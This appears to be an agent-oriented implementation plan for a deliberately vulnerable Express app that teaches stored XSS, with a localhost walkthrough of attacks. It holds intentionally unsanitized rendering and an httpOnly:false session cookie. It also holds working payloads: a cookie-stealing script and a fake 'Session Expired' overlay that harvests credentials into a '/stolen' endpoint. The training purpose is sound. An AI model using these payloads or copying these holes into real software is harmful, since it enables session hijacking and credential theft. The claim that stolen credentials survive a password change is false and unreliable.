# XSS Learning Platform Implementation Plan

> **For agentic workers:** REQUIRED: Use superpowers:subagent-driven-development (if subagents available) or superpowers:executing-plans to implement this plan. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build a deliberately vulnerable Node.js/Express web app for hands-on stored XSS exploitation — covering session hijacking and credential hijacking via injected overlay.

**Architecture:** Single Express app with in-memory storage. Three layers: `storage/store.js` (all state), `routes/auth.js` + `routes/posts.js` (HTTP handlers), and `server.js` (entry point + middleware). Posts are rendered as raw HTML strings — no sanitization, intentionally. No template engine.

**Tech Stack:** Node.js, Express 4, cookie-parser, uuid, jest + supertest

---

## Chunk 1: Project Setup & Storage

### Task 1: Project Setup

**Files:**
- Create: `package.json`

- [ ] **Step 1: Create package.json**

```json
{
  "name": "xss-learning-platform",
  "version": "1.0.0",
  "scripts": {
    "start": "node server.js",
    "test": "jest"
  },
  "dependencies": {
    "cookie-parser": "^1.4.6",
    "express": "^4.18.2",
    "uuid": "^9.0.0"
  },
  "devDependencies": {
    "jest": "^29.0.0",
    "supertest": "^6.3.0"
  }
}
```

- [ ] **Step 2: Install dependencies**

Run: `npm install`
Expected: `node_modules/` created, no errors, `package-lock.json` generated

- [ ] **Step 3: Commit**

```bash
git add package.json package-lock.json
git commit -m "chore: initialize project with dependencies"
```

---

### Task 2: In-Memory Store

**Files:**
- Create: `storage/store.js`
- Create: `storage/store.test.js`

**Responsibility:** Single source of truth for all runtime state. Exposes functions to create/find users, sessions, posts, and stolen data. No direct state mutation from outside this module. `resetStore()` is exported for test isolation.

- [ ] **Step 1: Write failing tests**

Create `storage/store.test.js`:

```js
const {
  createUser, findUserByUsername,
  createSession, findUserBySessionId, deleteSession,
  createPost, getPosts,
  recordStolenCookie, recordStolenCredentials, getStolenData,
  resetStore
} = require('./store');

beforeEach(() => resetStore());

describe('users', () => {
  test('createUser stores a user and returns it', () => {
    const user = createUser('alice', 'pass123');
    expect(user).toMatchObject({ username: 'alice', password: 'pass123' });
    expect(user.id).toBeDefined();
  });

  test('findUserByUsername returns user if exists', () => {
    createUser('alice', 'pass123');
    expect(findUserByUsername('alice')).toMatchObject({ username: 'alice' });
  });

  test('findUserByUsername returns null if not found', () => {
    expect(findUserByUsername('nobody')).toBeNull();
  });
});

describe('sessions', () => {
  test('createSession returns a session ID string', () => {
    const user = createUser('alice', 'pass123');
    const sid = createSession(user.id);
    expect(typeof sid).toBe('string');
    expect(sid.length).toBeGreaterThan(0);
  });

  test('findUserBySessionId returns the correct user', () => {
    const user = createUser('alice', 'pass123');
    const sid = createSession(user.id);
    expect(findUserBySessionId(sid)).toMatchObject({ username: 'alice' });
  });

  test('deleteSession removes the session', () => {
    const user = createUser('alice', 'pass123');
    const sid = createSession(user.id);
    deleteSession(sid);
    expect(findUserBySessionId(sid)).toBeNull();
  });
});

describe('posts', () => {
  test('createPost stores and returns a post with username', () => {
    const user = createUser('alice', 'pass123');
    const post = createPost(user.id, 'hello world');
    expect(post).toMatchObject({ authorId: user.id, username: 'alice', content: 'hello world' });
    expect(post.id).toBeDefined();
  });

  test('getPosts returns all posts newest first', () => {
    const user = createUser('alice', 'pass123');
    createPost(user.id, 'first');
    createPost(user.id, 'second');
    const posts = getPosts();
    expect(posts[0].content).toBe('second');
    expect(posts[1].content).toBe('first');
  });
});

describe('stolen data', () => {
  test('recordStolenCookie stores cookie string', () => {
    recordStolenCookie('sessionId=abc123');
    expect(getStolenData().cookies).toContain('sessionId=abc123');
  });

  test('recordStolenCredentials stores username and password', () => {
    recordStolenCredentials('alice', 'pass123');
    expect(getStolenData().credentials).toContainEqual({ username: 'alice', password: 'pass123' });
  });
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `npx jest storage/store.test.js`
Expected: FAIL — `Cannot find module './store'`

- [ ] **Step 3: Implement store.js**

Create `storage/store.js`:

```js
const { v4: uuidv4 } = require('uuid');

let state = {
  users: [],
  sessions: {},   // sessionId → userId
  posts: [],
  stolen: { cookies: [], credentials: [] }
};

function resetStore() {
  state = {
    users: [],
    sessions: {},
    posts: [],
    stolen: { cookies: [], credentials: [] }
  };
  seedUsers();
}

function seedUsers() {
  createUser('attacker', 'attacker123');
  createUser('victim', 'victim123');
}

// Users
function createUser(username, password) {
  const user = { id: uuidv4(), username, password };
  state.users.push(user);
  return user;
}

function findUserByUsername(username) {
  return state.users.find(u => u.username === username) || null;
}

// Sessions
function createSession(userId) {
  const sessionId = uuidv4();
  state.sessions[sessionId] = userId;
  return sessionId;
}

function findUserBySessionId(sessionId) {
  const userId = state.sessions[sessionId];
  if (!userId) return null;
  return state.users.find(u => u.id === userId) || null;
}

function deleteSession(sessionId) {
  delete state.sessions[sessionId];
}

// Posts
function createPost(authorId, content) {
  const author = state.users.find(u => u.id === authorId);
  const post = { id: uuidv4(), authorId, username: author ? author.username : 'unknown', content, createdAt: Date.now() };
  state.posts.push(post);
  return post;
}

function getPosts() {
  return [...state.posts].sort((a, b) => b.createdAt - a.createdAt);
}

// Stolen data
function recordStolenCookie(cookie) {
  state.stolen.cookies.push(cookie);
}

function recordStolenCredentials(username, password) {
  state.stolen.credentials.push({ username, password });
}

function getStolenData() {
  return state.stolen;
}

// Seed users on initial load
seedUsers();

module.exports = {
  createUser, findUserByUsername,
  createSession, findUserBySessionId, deleteSession,
  createPost, getPosts,
  recordStolenCookie, recordStolenCredentials, getStolenData,
  resetStore
};
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `npx jest storage/store.test.js`
Expected: All 10 tests PASS (note: `resetStore()` re-seeds `attacker` + `victim`, so the store is never truly empty — tests that create `alice` operate alongside those two pre-existing users)

- [ ] **Step 5: Commit**

```bash
git add storage/store.js storage/store.test.js
git commit -m "feat: add in-memory store with users, sessions, posts, stolen data"
```

---

## Chunk 2: Server, Routes & Views

### Task 3: Express Server Entry Point

**Files:**
- Create: `server.js`

**Responsibility:** Boot Express, configure middleware (cookie-parser, body parsing), mount routes, start listening on port 3000. Exported as a module for supertest.

- [ ] **Step 1: Create server.js**

```js
const express = require('express');
const cookieParser = require('cookie-parser');

const app = express();

app.use(express.urlencoded({ extended: false }));
app.use(express.json());
app.use(cookieParser());

const authRoutes = require('./routes/auth');
const postRoutes = require('./routes/posts');

app.use('/', authRoutes);
app.use('/', postRoutes);

const PORT = 3000;
if (require.main === module) {
  app.listen(PORT, () => console.log(`Running at http://localhost:${PORT}`));
}

module.exports = app;
```

- [ ] **Step 2: Verify server starts**

Run: `node server.js`
Expected: `Running at http://localhost:3000` printed — then Ctrl+C to stop

- [ ] **Step 3: Commit**

```bash
git add server.js
git commit -m "feat: add express server entry point with middleware"
```

---

### Task 4: Auth Routes

**Files:**
- Create: `routes/auth.js`
- Create: `routes/auth.test.js`
- Create: `views/register.html`
- Create: `views/login.html`

**Responsibility:** Handle registration (create user), login (verify password, set `httpOnly:false` session cookie), logout (clear session). Exports `getSessionUser` helper for use by posts route.

- [ ] **Step 1: Write failing tests**

Create `routes/auth.test.js`:

```js
const request = require('supertest');
const app = require('../server');
const { resetStore } = require('../storage/store');

beforeEach(() => resetStore());

describe('POST /register', () => {
  test('creates a new user and redirects to /login', async () => {
    const res = await request(app)
      .post('/register')
      .send('username=newuser&password=pass123');
    expect(res.status).toBe(302);
    expect(res.headers.location).toBe('/login');
  });

  test('rejects duplicate username with 400', async () => {
    await request(app).post('/register').send('username=attacker&password=x');
    const res = await request(app).post('/register').send('username=attacker&password=y');
    expect(res.status).toBe(400);
  });
});

describe('POST /login', () => {
  test('sets session cookie on valid login and redirects to /posts', async () => {
    const res = await request(app)
      .post('/login')
      .send('username=attacker&password=attacker123');
    expect(res.status).toBe(302);
    expect(res.headers.location).toBe('/posts');
    expect(res.headers['set-cookie']).toBeDefined();
    expect(res.headers['set-cookie'][0]).toContain('sessionId');
  });

  test('rejects invalid credentials with 401', async () => {
    const res = await request(app)
      .post('/login')
      .send('username=attacker&password=wrong');
    expect(res.status).toBe(401);
  });
});

describe('GET /logout', () => {
  test('clears session cookie and redirects to /login', async () => {
    const loginRes = await request(app)
      .post('/login')
      .send('username=attacker&password=attacker123');
    const cookie = loginRes.headers['set-cookie'][0];
    const res = await request(app).get('/logout').set('Cookie', cookie);
    expect(res.status).toBe(302);
    expect(res.headers.location).toBe('/login');
    expect(res.headers['set-cookie'][0]).toContain('sessionId=;');
  });
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `npx jest routes/auth.test.js`
Expected: FAIL — `Cannot find module '../routes/auth'`

- [ ] **Step 3: Create views**

Create `views/register.html`:

```html
<!DOCTYPE html>
<html>
<head><title>Register</title></head>
<body>
  <h1>Register</h1>
  <form method="POST" action="/register">
    <input name="username" placeholder="Username" required /><br/>
    <input name="password" type="password" placeholder="Password" required /><br/>
    <button type="submit">Register</button>
  </form>
  <p><a href="/login">Already have an account? Login</a></p>
</body>
</html>
```

Create `views/login.html`:

```html
<!DOCTYPE html>
<html>
<head><title>Login</title></head>
<body>
  <h1>Login</h1>
  <form method="POST" action="/login">
    <input name="username" placeholder="Username" required /><br/>
    <input name="password" type="password" placeholder="Password" required /><br/>
    <button type="submit">Login</button>
  </form>
  <p><a href="/register">No account? Register</a></p>
</body>
</html>
```

- [ ] **Step 4: Implement routes/auth.js**

Create `routes/auth.js`:

```js
const express = require('express');
const path = require('path');
const router = express.Router();
const {
  createUser, findUserByUsername,
  createSession, findUserBySessionId, deleteSession
} = require('../storage/store');

function getSessionUser(req) {
  const sessionId = req.cookies && req.cookies.sessionId;
  if (!sessionId) return null;
  return findUserBySessionId(sessionId);
}

router.get('/register', (req, res) => {
  res.sendFile(path.join(__dirname, '../views/register.html'));
});

router.post('/register', (req, res) => {
  const { username, password } = req.body;
  if (findUserByUsername(username)) {
    return res.status(400).send('Username already taken. <a href="/register">Try again</a>');
  }
  createUser(username, password);
  res.redirect('/login');
});

router.get('/login', (req, res) => {
  res.sendFile(path.join(__dirname, '../views/login.html'));
});

router.post('/login', (req, res) => {
  const { username, password } = req.body;
  const user = findUserByUsername(username);
  if (!user || user.password !== password) {
    return res.status(401).send('Invalid credentials. <a href="/login">Try again</a>');
  }
  const sessionId = createSession(user.id);
  // httpOnly: false — INTENTIONALLY INSECURE: allows JS to read document.cookie (session hijack demo)
  res.cookie('sessionId', sessionId, { httpOnly: false });
  res.redirect('/posts');
});

router.get('/logout', (req, res) => {
  const sessionId = req.cookies && req.cookies.sessionId;
  if (sessionId) deleteSession(sessionId);
  res.clearCookie('sessionId');
  res.redirect('/login');
});

module.exports = router;
module.exports.getSessionUser = getSessionUser;
```

- [ ] **Step 5: Run tests to verify they pass**

Run: `npx jest routes/auth.test.js`
Expected: All 5 tests PASS

- [ ] **Step 6: Commit**

```bash
git add routes/auth.js routes/auth.test.js views/register.html views/login.html
git commit -m "feat: add auth routes and views with intentionally insecure httpOnly:false cookie"
```

---

### Task 5: Posts Route & Stolen Endpoint

**Files:**
- Create: `routes/posts.js`
- Create: `routes/posts.test.js`

**Note:** The spec lists `views/posts.html` as a file, but the posts page is generated as an inline HTML string in this route (no separate file). This keeps things simpler and is intentional — the dynamic post content injection would require a template engine otherwise.

**Responsibility:** Serve the post feed with raw (unsanitized) HTML rendering, accept new posts, record stolen cookies/credentials, and serve the attacker's stolen data dashboard.

- [ ] **Step 1: Write failing tests**

Create `routes/posts.test.js`:

```js
const request = require('supertest');
const app = require('../server');
const { resetStore, createSession, findUserByUsername } = require('../storage/store');

beforeEach(() => resetStore());

function getAttackerCookie() {
  const user = findUserByUsername('attacker');
  const sid = createSession(user.id);
  return `sessionId=${sid}`;
}

describe('GET /posts', () => {
  test('redirects to /login if not authenticated', async () => {
    const res = await request(app).get('/posts');
    expect(res.status).toBe(302);
    expect(res.headers.location).toBe('/login');
  });

  test('returns 200 for authenticated user', async () => {
    const res = await request(app).get('/posts').set('Cookie', getAttackerCookie());
    expect(res.status).toBe(200);
  });
});

describe('POST /posts', () => {
  test('creates post and redirects to /posts', async () => {
    const res = await request(app)
      .post('/posts')
      .set('Cookie', getAttackerCookie())
      .send('content=hello');
    expect(res.status).toBe(302);
    expect(res.headers.location).toBe('/posts');
  });

  test('renders post content RAW without sanitization — this IS the XSS vulnerability', async () => {
    const xssPayload = '<script>alert("xss")</script>';
    await request(app)
      .post('/posts')
      .set('Cookie', getAttackerCookie())
      .send(`content=${encodeURIComponent(xssPayload)}`);
    const res = await request(app).get('/posts').set('Cookie', getAttackerCookie());
    // Raw script tag must be present in the HTML — no encoding applied
    expect(res.text).toContain(xssPayload);
  });
});

describe('GET /stolen', () => {
  test('records stolen cookie from query param', async () => {
    await request(app).get('/stolen?cookie=sessionId%3Dabc123');
    const res = await request(app).get('/stolen');
    expect(res.text).toContain('sessionId=abc123');
  });

  test('records stolen credentials from query params', async () => {
    await request(app).get('/stolen?user=victim&pass=victim123');
    const res = await request(app).get('/stolen');
    expect(res.text).toContain('victim');
    expect(res.text).toContain('victim123');
  });
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `npx jest routes/posts.test.js`
Expected: FAIL — `Cannot find module '../routes/posts'`

- [ ] **Step 3: Implement routes/posts.js**

Create `routes/posts.js`:

```js
const express = require('express');
const router = express.Router();
const { getSessionUser } = require('./auth');
const {
  createPost, getPosts, findUserByUsername,
  recordStolenCookie, recordStolenCredentials, getStolenData
} = require('../storage/store');

router.get('/posts', (req, res) => {
  const user = getSessionUser(req);
  if (!user) return res.redirect('/login');

  const posts = getPosts();
  const postsHtml = posts.length
    ? posts.map(p => `
        <div style="border:1px solid #ccc; margin:8px; padding:8px;">
          <strong>${p.username}</strong><br/>
          ${p.content}
        </div>`).join('')
    : '<p>No posts yet.</p>';

  // INTENTIONALLY VULNERABLE: post content injected raw into HTML — no sanitization
  res.send(`<!DOCTYPE html>
<html>
<head><title>Posts</title></head>
<body>
  <h1>Posts</h1>
  <p>Logged in as: <strong>${user.username}</strong> | <a href="/logout">Logout</a> | <a href="/stolen">Stolen Data</a></p>

  <form method="POST" action="/posts">
    <textarea name="content" placeholder="Write a post..." rows="3" cols="50"></textarea><br/>
    <button type="submit">Post</button>
  </form>

  <hr/>
  <h2>Feed</h2>
  ${postsHtml}

  <hr/>
  <h2>Login</h2>
  <form id="loginForm" method="POST" action="/login">
    <input name="username" placeholder="Username" /><br/>
    <input name="password" type="password" placeholder="Password" /><br/>
    <button type="submit">Login</button>
  </form>
</body>
</html>`);
});

router.post('/posts', (req, res) => {
  const user = getSessionUser(req);
  if (!user) return res.redirect('/login');
  // INTENTIONALLY VULNERABLE: no sanitization applied to content
  createPost(user.id, req.body.content);
  res.redirect('/posts');
});

// Attacker's data collection endpoint
// Receives stolen data from injected scripts, displays captured cookies and credentials
router.get('/stolen', (req, res) => {
  if (req.query.cookie) recordStolenCookie(req.query.cookie);
  if (req.query.user) recordStolenCredentials(req.query.user, req.query.pass || '');

  const data = getStolenData();
  const cookiesHtml = data.cookies.length
    ? data.cookies.map(c => `<li><code>${c}</code></li>`).join('')
    : '<li>None yet</li>';
  const credsHtml = data.credentials.length
    ? data.credentials.map(c => `<li><code>${c.username}</code> / <code>${c.password}</code></li>`).join('')
    : '<li>None yet</li>';

  res.send(`<!DOCTYPE html>
<html>
<head><title>Stolen Data</title></head>
<body>
  <h1>Stolen Data</h1>
  <h2>Session Cookies</h2>
  <ul>${cookiesHtml}</ul>
  <h2>Credentials</h2>
  <ul>${credsHtml}</ul>
  <p><a href="/posts">Back to posts</a></p>
</body>
</html>`);
});

module.exports = router;
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `npx jest routes/posts.test.js`
Expected: All 6 tests PASS

- [ ] **Step 5: Run full test suite**

Run: `npx jest`
Expected: All tests PASS across all 3 test files

- [ ] **Step 6: Commit**

```bash
git add routes/posts.js routes/posts.test.js
git commit -m "feat: add posts feed and stolen data endpoint (intentionally vulnerable to stored XSS)"
```

---

### Task 6: Manual Attack Walkthrough

No code changes — this is the hands-on demo guide.

**Prerequisites:**
- Run `node server.js`
- Open two browser windows: **Window A** (attacker) and **Window B** (victim)

---

#### Attack 1: Session Hijack

- [ ] **Step 1: Attacker posts XSS payload**

Window A: Go to `http://localhost:3000/login`, login as `attacker` / `attacker123`.
Go to `/posts`. Submit this as a post:

```html
<script>fetch('/stolen?cookie='+document.cookie)</script>
```

- [ ] **Step 2: Attacker logs out**

Window A: Click Logout.

- [ ] **Step 3: Victim triggers the script**

Window B: Go to `/login`, login as `victim` / `victim123`.
Go to `/posts` — the script fires automatically, sending victim's cookie to `/stolen`.

- [ ] **Step 4: Attacker steals the session**

Window A: Go to `http://localhost:3000/stolen`.
You will see victim's session ID (e.g. `sessionId=some-uuid`).

Open DevTools (F12) → Application tab → Cookies → `http://localhost:3000`.
Set the `sessionId` cookie value to the stolen UUID.
Navigate to `/posts` — you are now authenticated as victim without knowing their password.

---

#### Attack 2: Credential Hijack via Injected Overlay

- [ ] **Step 1: Attacker posts credential-harvesting payload**

Window A: Login as `attacker`, go to `/posts`, submit this post:

```html
<script>
(function() {
  var overlay = document.createElement('div');
  overlay.style = 'position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.7);z-index:9999;display:flex;align-items:center;justify-content:center';
  overlay.innerHTML = '<div style="background:#fff;padding:30px;border-radius:4px;min-width:300px">'
    + '<h2>Session Expired</h2>'
    + '<p>Please log in again to continue.</p>'
    + '<form id="fakeForm">'
    + '<input name="username" placeholder="Username" style="display:block;margin:8px 0;width:100%"/>'
    + '<input name="password" type="password" placeholder="Password" style="display:block;margin:8px 0;width:100%"/>'
    + '<button type="submit">Login</button>'
    + '</form></div>';
  document.body.appendChild(overlay);
  document.getElementById('fakeForm').addEventListener('submit', function(e) {
    e.preventDefault();
    var u = this.querySelector('[name=username]').value;
    var p = this.querySelector('[name=password]').value;
    fetch('/stolen?user=' + encodeURIComponent(u) + '&pass=' + encodeURIComponent(p));
    overlay.remove();
  });
})();
</script>
```

- [ ] **Step 2: Victim sees the overlay and types credentials**

Window B: Visit `/posts`. A grey overlay appears with "Session Expired — Please log in again".
Type credentials (`victim` / `victim123`) and click Login.
The overlay disappears (looks like a successful login). Credentials were silently sent to `/stolen`.
Note: the victim is on the **real domain with the real certificate** — the browser shows no warning.

- [ ] **Step 3: Attacker harvests credentials**

Window A: Go to `/stolen` — captured username and password are listed.
Note: these credentials work permanently, even after password change or session expiry.

---

#### Observation: Why httpOnly Matters

- [ ] **Step 1: Enable httpOnly protection**

In `routes/auth.js`, change the cookie line from:
```js
res.cookie('sessionId', sessionId, { httpOnly: false });
```
to:
```js
res.cookie('sessionId', sessionId, { httpOnly: true });
```

Restart the server, repeat Attack 1. Go to `/stolen` — the cookie list will be empty. `document.cookie` returns an empty string because the browser blocks JS access to `httpOnly` cookies.

- [ ] **Step 2: Observe credential hijack still works**

Repeat Attack 2 with `httpOnly: true` — credentials are still captured. The `httpOnly` flag has no effect on form field values.

- [ ] **Step 3: Revert to httpOnly: false for future sessions**

Change back in `routes/auth.js`:
```js
res.cookie('sessionId', sessionId, { httpOnly: false });
```

Then restore the file to a clean git state:
```bash
git restore routes/auth.js
```
